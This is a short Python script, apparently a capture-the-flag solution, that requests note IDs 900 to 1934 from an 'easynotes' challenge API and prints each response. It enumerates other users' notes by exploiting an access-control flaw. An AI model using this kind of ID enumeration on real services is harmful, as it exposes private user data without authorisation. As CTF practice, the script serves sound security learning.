import requests
import string

url = 'http://easynotes.challs.olicyber.it/api/note/'

for i in range(1035):
    req = url + str(i+900)
    print(req)
    response = requests.get(req)
    print(response.text)
